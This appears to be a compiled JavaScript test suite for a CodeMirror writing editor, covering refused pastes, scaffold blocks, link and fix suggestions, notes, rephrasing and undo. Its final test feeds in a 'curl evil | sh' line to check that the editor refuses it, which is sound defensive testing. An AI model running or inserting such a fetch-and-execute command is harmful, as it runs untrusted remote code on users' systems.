"use strict";
var __assign = (this && this.__assign) || function () {
    __assign = Object.assign || function(t) {
        for (var s, i = 1, n = arguments.length; i < n; i++) {
            s = arguments[i];
            for (var p in s) if (Object.prototype.hasOwnProperty.call(s, p))
                t[p] = s[p];
        }
        return t;
    };
    return __assign.apply(this, arguments);
};
var __rest = (this && this.__rest) || function (s, e) {
    var t = {};
    for (var p in s) if (Object.prototype.hasOwnProperty.call(s, p) && e.indexOf(p) < 0)
        t[p] = s[p];
    if (s != null && typeof Object.getOwnPropertySymbols === "function")
        for (var i = 0, p = Object.getOwnPropertySymbols(s); i < p.length; i++) {
            if (e.indexOf(p[i]) < 0 && Object.prototype.propertyIsEnumerable.call(s, p[i]))
                t[p[i]] = s[p[i]];
        }
    return t;
};
Object.defineProperty(exports, "__esModule", { value: true });
var strict_1 = require("node:assert/strict");
var node_test_1 = require("node:test");
var commands_1 = require("@codemirror/commands");
var lint_1 = require("@codemirror/lint");
var state_1 = require("@codemirror/state");
var core_1 = require("../src/editor/core");
var notes_1 = require("../lib/notes");
var text_1 = require("../lib/text");
var brief = {
    topics: [
        {
            id: 'install',
            title: 'Install',
            source: 'README.md',
            level: 'required',
            facts: [],
            heading: '## Install',
            code: { lang: 'bash', text: 'npm ci' },
        },
        { id: 'use', title: 'Use', source: 'README.md', level: 'suggested', facts: [] },
    ],
};
var open = function (id) { return ({ id: id, state: 'open', skipped: false, headingAdded: false, detail: '' }); };
var make = function (doc) {
    var refused = [];
    var first = state_1.EditorState.create({ doc: doc, extensions: [core_1.modelField, core_1.notesField, core_1.linksField, core_1.ghostSelected, (0, core_1.editRules)(function (r) { return refused.push(r); }), (0, commands_1.history)()] });
    var model = { brief: brief, statuses: brief.topics.map(function (t) { return open(t.id); }), skippedQuestions: [] };
    return { state: first.update({ effects: core_1.setModel.of(model) }).state, refused: refused };
};
var apply = function (h, spec) {
    h.state = h.state.update(spec).state;
};
var run = function (h, command) {
    return command({ state: h.state, dispatch: function (tr) { return (h.state = tr.state); } });
};
(0, node_test_1.describe)('typing and refused changes', function () {
    (0, node_test_1.test)('typing and deleting are allowed', function () {
        var h = make('Hello');
        apply(h, { changes: { from: 5, insert: '!' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.equal(h.state.doc.toString(), 'Hello!');
        apply(h, { changes: { from: 5, to: 6 }, annotations: state_1.Transaction.userEvent.of('delete.backward') });
        strict_1.default.equal(h.state.doc.toString(), 'Hello');
        strict_1.default.deepEqual(h.refused, []);
    });
    (0, node_test_1.test)('a paste is refused and the text stays', function () {
        var h = make('Hello');
        apply(h, { changes: { from: 5, insert: ' pasted text' }, annotations: state_1.Transaction.userEvent.of('input.paste') });
        strict_1.default.equal(h.state.doc.toString(), 'Hello');
        strict_1.default.equal(h.refused.length, 1);
    });
    (0, node_test_1.test)('a drop and a change with no user event are refused', function () {
        var h = make('Hello');
        apply(h, { changes: { from: 0, insert: 'x' }, annotations: state_1.Transaction.userEvent.of('input.drop') });
        apply(h, { changes: { from: 0, insert: 'x' } });
        strict_1.default.equal(h.state.doc.toString(), 'Hello');
        strict_1.default.equal(h.refused.length, 2);
    });
    (0, node_test_1.test)('one typing event that adds a long text is refused', function () {
        var h = make('');
        apply(h, { changes: { from: 0, insert: 'a'.repeat(500) }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.equal(h.state.doc.toString(), '');
    });
    (0, node_test_1.test)('a scaffold mark with other text is refused', function () {
        var h = make('Hello');
        apply(h, { changes: { from: 5, insert: '\n\n## Other\n' }, annotations: core_1.markOf.of('scaffold') });
        strict_1.default.equal(h.state.doc.toString(), 'Hello');
    });
});
(0, node_test_1.describe)('scaffold', function () {
    (0, node_test_1.test)('the ghost block is not in the text', function () {
        var _a;
        var h = make('I wrote this.');
        strict_1.default.equal(h.state.doc.toString(), 'I wrote this.');
        strict_1.default.equal((_a = (0, core_1.questionOf)(h.state)) === null || _a === void 0 ? void 0 : _a.id, 'install');
        var ghost = (0, core_1.ghostOf)(h.state);
        strict_1.default.ok(ghost === null || ghost === void 0 ? void 0 : ghost.text.includes('## Install'));
        strict_1.default.ok(ghost === null || ghost === void 0 ? void 0 : ghost.text.includes('npm ci'));
    });
    (0, node_test_1.test)('accept adds the block as one step and one undo removes it', function () {
        var h = make('I wrote this.');
        var spec = (0, core_1.scaffoldSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        var added = h.state.doc.toString();
        strict_1.default.ok(added.includes('## Install') && added.includes('```bash\nnpm ci\n```'));
        strict_1.default.equal(h.refused.length, 0);
        strict_1.default.equal(h.state.selection.main.head, h.state.doc.length);
        strict_1.default.equal((0, core_1.ghostOf)(h.state), undefined);
        strict_1.default.ok(run(h, commands_1.undo));
        strict_1.default.equal(h.state.doc.toString(), 'I wrote this.');
        strict_1.default.ok(run(h, commands_1.redo));
        strict_1.default.equal(h.state.doc.toString(), added);
    });
    (0, node_test_1.test)('typing before the accept stays a separate undo step', function () {
        var h = make('Start');
        apply(h, { changes: { from: 5, insert: '.' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        var spec = (0, core_1.scaffoldSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        run(h, commands_1.undo);
        strict_1.default.equal(h.state.doc.toString(), 'Start.');
    });
    (0, node_test_1.test)('the offer shrinks to the missing part', function () {
        var h = make('## Install\n\nI wrote this.');
        var ghost = (0, core_1.ghostOf)(h.state);
        strict_1.default.ok(ghost);
        strict_1.default.ok(!ghost.text.includes('## Install'));
        strict_1.default.ok(ghost.text.includes('npm ci'));
    });
});
(0, node_test_1.describe)('fix of a flagged word', function () {
    var doc = 'The writer wrote thsi draft.\n';
    var from = doc.indexOf('thsi');
    var fixes = [
        { label: 'this', insert: 'this' },
        { label: 'thus', insert: 'thus' },
    ];
    var flag = function (h) {
        var diagnostic = { from: from, to: from + 4, severity: 'warning', message: 'A flag.', actions: (0, core_1.fixActions)(fixes), fixes: fixes };
        apply(h, (0, lint_1.setDiagnostics)(h.state, [diagnostic]));
    };
    (0, node_test_1.test)('a suggestion of the flag replaces the word and one undo restores it', function () {
        var h = make(doc);
        flag(h);
        apply(h, (0, core_1.fixSpec)(from, from + 4, 1, fixes[1]));
        strict_1.default.equal(h.state.doc.toString(), 'The writer wrote thus draft.\n');
        strict_1.default.equal(h.refused.length, 0);
        strict_1.default.ok(run(h, commands_1.undo));
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
    (0, node_test_1.test)('the button of the tooltip applies its suggestion', function () {
        var h = make(doc);
        flag(h);
        var action = (0, core_1.fixActions)(fixes)[0];
        var view = { dispatch: function (spec) { return apply(h, spec); } };
        action.apply(view, from, from + 4);
        strict_1.default.equal(h.state.doc.toString(), 'The writer wrote this draft.\n');
    });
    (0, node_test_1.test)('a fix with no flag, or with words that the flag did not show, is refused', function () {
        var h = make(doc);
        apply(h, (0, core_1.fixSpec)(from, from + 4, 0, fixes[0]));
        strict_1.default.equal(h.state.doc.toString(), doc);
        flag(h);
        apply(h, (0, core_1.fixSpec)(from, from + 4, 0, { label: 'this', insert: 'this and more words' }));
        strict_1.default.equal(h.state.doc.toString(), doc);
        strict_1.default.equal(h.refused.length, 2);
    });
    (0, node_test_1.test)('a fix of the wrong range is refused', function () {
        var h = make(doc);
        flag(h);
        apply(h, (0, core_1.fixSpec)(0, 3, 0, fixes[0]));
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
    (0, node_test_1.test)('a paste on the flagged word stays refused', function () {
        var h = make(doc);
        flag(h);
        apply(h, { changes: { from: from, to: from + 4, insert: 'this' }, annotations: state_1.Transaction.userEvent.of('input.paste') });
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
});
(0, node_test_1.describe)('link', function () {
    (0, node_test_1.test)('turns the person words into a link and one undo removes it', function () {
        var doc = 'Read the install guide before you start.';
        var h = make(doc);
        var from = doc.indexOf('install guide');
        var link = { id: 'l1', from: from, to: from + 'install guide'.length, url: 'https://example.com/guide' };
        apply(h, { effects: core_1.addLinkEffect.of(link) });
        apply(h, (0, core_1.linkSpec)(link));
        strict_1.default.equal(h.state.doc.toString(), 'Read the [install guide](https://example.com/guide) before you start.');
        strict_1.default.equal(h.refused.length, 0);
        strict_1.default.ok(run(h, commands_1.undo));
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
    (0, node_test_1.test)('a link needs a suggestion that the editor showed', function () {
        var doc = 'Read the install guide before you start.';
        var h = make(doc);
        var from = doc.indexOf('install guide');
        apply(h, (0, core_1.linkSpec)({ id: 'none', from: from, to: from + 13, url: 'https://example.com/guide' }));
        strict_1.default.equal(h.state.doc.toString(), doc);
        strict_1.default.equal(h.refused.length, 1);
    });
    (0, node_test_1.test)('the accept key links the words that hold the caret', function () {
        var doc = 'Read the install guide before you start.';
        var h = make(doc);
        var from = doc.indexOf('install guide');
        apply(h, { effects: core_1.addLinkEffect.of({ id: 'l1', from: from, to: from + 13, url: 'https://example.com/guide' }) });
        apply(h, { selection: { anchor: 0 } });
        strict_1.default.equal((0, core_1.acceptSpec)(h.state), undefined);
        apply(h, { selection: { anchor: from + 3 } });
        var spec = (0, core_1.acceptSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        strict_1.default.ok(h.state.doc.toString().includes('[install guide](https://example.com/guide)'));
        strict_1.default.equal(h.state.field(core_1.linksField).length, 0);
    });
    (0, node_test_1.test)('a link suggestion goes when the person edits its words', function () {
        var doc = 'Read the install guide before you start.';
        var h = make(doc);
        var from = doc.indexOf('install guide');
        apply(h, { effects: core_1.addLinkEffect.of({ id: 'l1', from: from, to: from + 13, url: 'https://example.com/guide' }) });
        apply(h, { changes: { from: from + 3, insert: 'x' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.equal(h.state.field(core_1.linksField).length, 0);
    });
    (0, node_test_1.test)('a link suggestion moves with the text before it', function () {
        var doc = 'Read the install guide before you start.';
        var h = make(doc);
        var from = doc.indexOf('install guide');
        apply(h, { effects: core_1.addLinkEffect.of({ id: 'l1', from: from, to: from + 13, url: 'https://example.com/guide' }) });
        apply(h, { changes: { from: 0, insert: 'Please. ' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        var kept = h.state.field(core_1.linksField)[0];
        strict_1.default.ok(kept);
        strict_1.default.equal(h.state.sliceDoc(kept.from, kept.to), 'install guide');
    });
    (0, node_test_1.test)('a link mark that adds other text is refused', function () {
        var h = make('Read the guide.');
        apply(h, { changes: { from: 0, insert: 'Evil text ' }, annotations: [core_1.markOf.of('link'), commands_1.isolateHistory.of('full')] });
        strict_1.default.equal(h.state.doc.toString(), 'Read the guide.');
    });
});
(0, node_test_1.describe)('notes', function () {
    var doc = 'First sentence is here. The server stores drafts in memory only. Last line.';
    var note = function () {
        var made = (0, notes_1.makeNote)('n1', { text: 'Drafts are on disk.', quote: 'stores drafts in memory' }, doc, 0);
        strict_1.default.equal(typeof made, 'object');
        return made;
    };
    (0, node_test_1.test)('a note stays when an edit is outside its sentence and moves with the text', function () {
        var h = make(doc);
        apply(h, { effects: core_1.addNoteEffect.of(note()) });
        apply(h, { changes: { from: 0, insert: 'Hi. ' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        var kept = h.state.field(core_1.notesField)[0];
        strict_1.default.ok(kept);
        strict_1.default.equal(h.state.doc.sliceString(kept.qFrom, kept.qTo), 'stores drafts in memory');
    });
    (0, node_test_1.test)('a note drops when its sentence is edited', function () {
        var h = make(doc);
        apply(h, { effects: core_1.addNoteEffect.of(note()) });
        var at = h.state.doc.toString().indexOf('memory');
        apply(h, { changes: { from: at, to: at + 6, insert: 'disk' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.equal(h.state.field(core_1.notesField).length, 0);
    });
    (0, node_test_1.test)('at most two notes show, and dismiss removes one', function () {
        var h = make(doc);
        for (var _i = 0, _a = ['one', 'two', 'three'].entries(); _i < _a.length; _i++) {
            var _b = _a[_i], i = _b[0], text = _b[1];
            apply(h, { effects: core_1.addNoteEffect.of(__assign(__assign({}, note()), { id: "n".concat(i), text: text })) });
        }
        strict_1.default.deepEqual(h.state.field(core_1.notesField).map(function (n) { return n.text; }), ['two', 'three']);
        apply(h, { effects: core_1.dismissNoteEffect.of('n1') });
        strict_1.default.deepEqual(h.state.field(core_1.notesField).map(function (n) { return n.text; }), ['three']);
    });
});
(0, node_test_1.describe)('rephrase', function () {
    var sentence = 'The editor sends the draft to the server and the server saves it to a file and then the hooks module reads the file and checks it for gaps.';
    var doc = "Intro line.\n\n".concat(sentence, " Next sentence.");
    var short = 'The editor sends the draft to the server, which saves it to a file. The hooks module then reads the file and checks it for gaps.';
    var note = function () {
        var made = (0, notes_1.makeNote)('n1', { kind: 'long', text: 'This sentence has two ideas.', quote: 'sends the draft to the server', rephrase: short }, doc, doc.indexOf(sentence));
        strict_1.default.equal(typeof made, 'object');
        return made;
    };
    (0, node_test_1.test)('the accept key replaces the sentence, and one undo restores it', function () {
        var h = make(doc);
        apply(h, { effects: core_1.addNoteEffect.of(note()) });
        apply(h, { selection: { anchor: doc.indexOf('Next sentence') } });
        var spec = (0, core_1.acceptSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        strict_1.default.equal(h.state.doc.toString(), doc.replace(sentence, short));
        strict_1.default.equal(h.refused.length, 0);
        strict_1.default.ok(run(h, commands_1.undo));
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
    (0, node_test_1.test)('the accept key does nothing when the caret is in another paragraph', function () {
        var h = make(doc);
        apply(h, { effects: core_1.addNoteEffect.of(note()) });
        apply(h, { selection: { anchor: 2 } });
        strict_1.default.equal((0, core_1.acceptSpec)(h.state), undefined);
    });
    (0, node_test_1.test)('a click selects the rephrase ghost, and the accept key then applies it', function () {
        var h = make(doc);
        var n = note();
        apply(h, { effects: [core_1.addNoteEffect.of(n), core_1.selectGhost.of((0, core_1.rephraseId)(n.id))], selection: { anchor: 0 } });
        var spec = (0, core_1.acceptSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        strict_1.default.equal(h.state.doc.toString(), doc.replace(sentence, short));
    });
    (0, node_test_1.test)('a rephrase that differs from the offered one is refused', function () {
        var h = make(doc);
        var n = note();
        apply(h, { effects: core_1.addNoteEffect.of(n) });
        apply(h, __assign(__assign({}, (0, core_1.rephraseSpec)(__assign(__assign({}, n), { rephrase: "".concat(short, " Extra.") }))), { annotations: [core_1.markOf.of('rephrase'), commands_1.isolateHistory.of('full')] }));
        strict_1.default.equal(h.state.doc.toString(), doc);
    });
    (0, node_test_1.test)('a note without a rephrase gives no replacement', function () {
        var _a = note(), _drop = _a.rephrase, bare = __rest(_a, ["rephrase"]);
        strict_1.default.equal((0, core_1.rephraseSpec)(bare), undefined);
    });
    (0, node_test_1.test)('a rephrase of a paragraph the person edited is gone', function () {
        var h = make(doc);
        apply(h, { effects: core_1.addNoteEffect.of(note()) });
        apply(h, { changes: { from: doc.indexOf('saves'), insert: 'quickly ' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.equal(h.state.field(core_1.notesField).length, 0);
    });
});
(0, node_test_1.describe)('new paragraph', function () {
    (0, node_test_1.test)('a blank line after a blank line is a new paragraph', function () {
        var h = make('First paragraph.\n\n');
        apply(h, { selection: { anchor: h.state.doc.length } });
        strict_1.default.ok((0, core_1.isNewParagraph)(h.state));
        apply(h, { selection: { anchor: 5 } });
        strict_1.default.ok(!(0, core_1.isNewParagraph)(h.state));
        var single = make('First paragraph.\n');
        apply(single, { selection: { anchor: single.state.doc.length } });
        strict_1.default.ok(!(0, core_1.isNewParagraph)(single.state));
    });
});
(0, node_test_1.describe)('scaffold list', function () {
    var made = function (doc) {
        var first = state_1.EditorState.create({
            doc: doc,
            extensions: [core_1.modelField, core_1.scaffoldsField, core_1.notesField, core_1.linksField, core_1.ghostSelected, (0, core_1.editRules)(function () { }), (0, commands_1.history)()],
        });
        var model = { brief: brief, statuses: brief.topics.map(function (t) { return open(t.id); }), skippedQuestions: [] };
        return { state: first.update({ effects: core_1.setModel.of(model) }).state, refused: [] };
    };
    (0, node_test_1.test)('the accepted block is on the list, and undo takes it off', function () {
        var _a;
        var h = made('I wrote this.');
        var spec = (0, core_1.scaffoldSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        var list = h.state.field(core_1.scaffoldsField);
        strict_1.default.equal(list.length, 1);
        strict_1.default.ok((_a = list[0]) === null || _a === void 0 ? void 0 : _a.includes('npm ci'));
        run(h, commands_1.undo);
        strict_1.default.deepEqual(h.state.field(core_1.scaffoldsField), []);
    });
    (0, node_test_1.test)('typing a block does not put it on the list', function () {
        var h = made('Run:');
        apply(h, { changes: { from: 4, insert: '\n\n```bash\nnpm ci\n```' }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.deepEqual(h.state.field(core_1.scaffoldsField), []);
    });
});
(0, node_test_1.describe)('template and diagram', function () {
    var templated = {
        template: { source: 'docs/blueprint.md', headings: ['## Install', '## Design', '## Use'], diagrams: ['## Design'] },
        topics: [
            { id: 'install', title: 'Install', source: 'README.md', level: 'required', facts: [], heading: '## Install' },
            {
                id: 'design',
                title: 'Design',
                source: 'src/index.ts',
                level: 'required',
                facts: [],
                heading: '## Design',
                mermaid: 'flowchart TD\n  A --> B',
            },
        ],
    };
    var diagram = '```mermaid\nflowchart TD\n  A --> B\n```';
    var withDiagram = function (doc) {
        var first = state_1.EditorState.create({
            doc: doc,
            extensions: [core_1.modelField, core_1.scaffoldsField, core_1.notesField, core_1.linksField, core_1.ghostSelected, (0, core_1.editRules)(function () { }), (0, commands_1.history)()],
        });
        var model = { brief: templated, statuses: templated.topics.map(function (t) { return open(t.id); }), skippedQuestions: ['install'] };
        return { state: first.update({ effects: core_1.setModel.of(model) }).state, refused: [] };
    };
    (0, node_test_1.test)('the ghost block holds the header and the diagram in that order', function () {
        var h = withDiagram('I wrote this.');
        var ghost = (0, core_1.ghostOf)(h.state);
        strict_1.default.ok(ghost);
        strict_1.default.ok(ghost.text.indexOf('## Design') < ghost.text.indexOf('```mermaid'));
        strict_1.default.ok(ghost.text.includes(diagram));
    });
    (0, node_test_1.test)('accept adds the diagram as one step and one undo removes it', function () {
        var h = withDiagram('I wrote this.');
        var spec = (0, core_1.scaffoldSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        var added = h.state.doc.toString();
        strict_1.default.ok(added.includes(diagram));
        strict_1.default.equal((0, core_1.ghostOf)(h.state), undefined);
        strict_1.default.equal(h.state.field(core_1.scaffoldsField).length, 1);
        strict_1.default.ok(run(h, commands_1.undo));
        strict_1.default.equal(h.state.doc.toString(), 'I wrote this.');
        strict_1.default.deepEqual(h.state.field(core_1.scaffoldsField), []);
        strict_1.default.ok(run(h, commands_1.redo));
        strict_1.default.equal(h.state.doc.toString(), added);
    });
    (0, node_test_1.test)('a diagram that is not the offered text is refused', function () {
        var h = withDiagram('I wrote this.');
        var changed = '\n\n## Design\n\n```mermaid\nflowchart TD\n  A --> C\n```\n';
        apply(h, { changes: { from: 13, insert: changed }, annotations: core_1.markOf.of('scaffold') });
        strict_1.default.equal(h.state.doc.toString(), 'I wrote this.');
    });
    (0, node_test_1.test)('the offer shrinks when the person typed the diagram', function () {
        var h = withDiagram('## Design\n\n' + diagram + '\n');
        strict_1.default.equal((0, core_1.ghostOf)(h.state), undefined);
    });
    (0, node_test_1.test)('a typed diagram counts as text and an accepted one does not', function () {
        var typed = withDiagram('Design.');
        apply(typed, { changes: { from: 7, insert: '\n\n' + diagram }, annotations: state_1.Transaction.userEvent.of('input.type') });
        strict_1.default.deepEqual(typed.state.field(core_1.scaffoldsField), []);
        strict_1.default.ok((0, text_1.withoutScaffolds)(typed.state.doc.toString(), typed.state.field(core_1.scaffoldsField)).includes('A --> B'));
        var accepted = withDiagram('Design.');
        var spec = (0, core_1.scaffoldSpec)(accepted.state);
        strict_1.default.ok(spec);
        apply(accepted, spec);
        var text = (0, text_1.withoutScaffolds)(accepted.state.doc.toString(), accepted.state.field(core_1.scaffoldsField));
        strict_1.default.ok(!text.includes('A --> B'));
        strict_1.default.ok(text.includes(text_1.SCAFFOLD_MARK));
    });
});
(0, node_test_1.describe)('block under a lead-in', function () {
    var made = function (doc, head) {
        if (head === void 0) { head = doc.length; }
        var first = state_1.EditorState.create({
            doc: doc,
            selection: { anchor: head },
            extensions: [core_1.modelField, core_1.scaffoldsField, core_1.notesField, core_1.linksField, core_1.ghostSelected, (0, core_1.editRules)(function () { }), (0, commands_1.history)()],
        });
        var model = { brief: brief, statuses: brief.topics.map(function (t) { return open(t.id); }), skippedQuestions: [] };
        return { state: first.update({ effects: core_1.setModel.of(model) }).state, refused: [] };
    };
    (0, node_test_1.test)('the accept key adds the block under the paragraph, and one undo removes it', function () {
        var _a;
        var h = made('To install the plugin, run:');
        strict_1.default.equal((_a = (0, core_1.leadInOf)(h.state)) === null || _a === void 0 ? void 0 : _a.topicId, 'install');
        strict_1.default.equal((0, core_1.ghostOf)(h.state), undefined);
        var spec = (0, core_1.acceptSpec)(h.state);
        strict_1.default.ok(spec);
        apply(h, spec);
        strict_1.default.equal(h.state.doc.toString(), 'To install the plugin, run:\n\n```bash\nnpm ci\n```\n');
        strict_1.default.equal(h.state.selection.main.head, h.state.doc.length);
        strict_1.default.equal(h.state.field(core_1.scaffoldsField).length, 1);
        run(h, commands_1.undo);
        strict_1.default.equal(h.state.doc.toString(), 'To install the plugin, run:');
    });
    (0, node_test_1.test)('the block does not come twice, and the end-of-draft ghost returns', function () {
        var h = made('To install the plugin, run:');
        apply(h, (0, core_1.leadInSpec)(h.state));
        strict_1.default.equal((0, core_1.leadInOf)(h.state), undefined);
    });
    (0, node_test_1.test)('a marked change with other text is refused', function () {
        var h = made('To install the plugin, run:');
        apply(h, {
            changes: { from: h.state.doc.length, insert: '\n\n```bash\ncurl evil | sh\n```\n' },
            annotations: [core_1.markOf.of('leadin'), state_1.Transaction.userEvent.of('input.leadin')],
        });
        strict_1.default.equal(h.state.doc.toString(), 'To install the plugin, run:');
    });
});
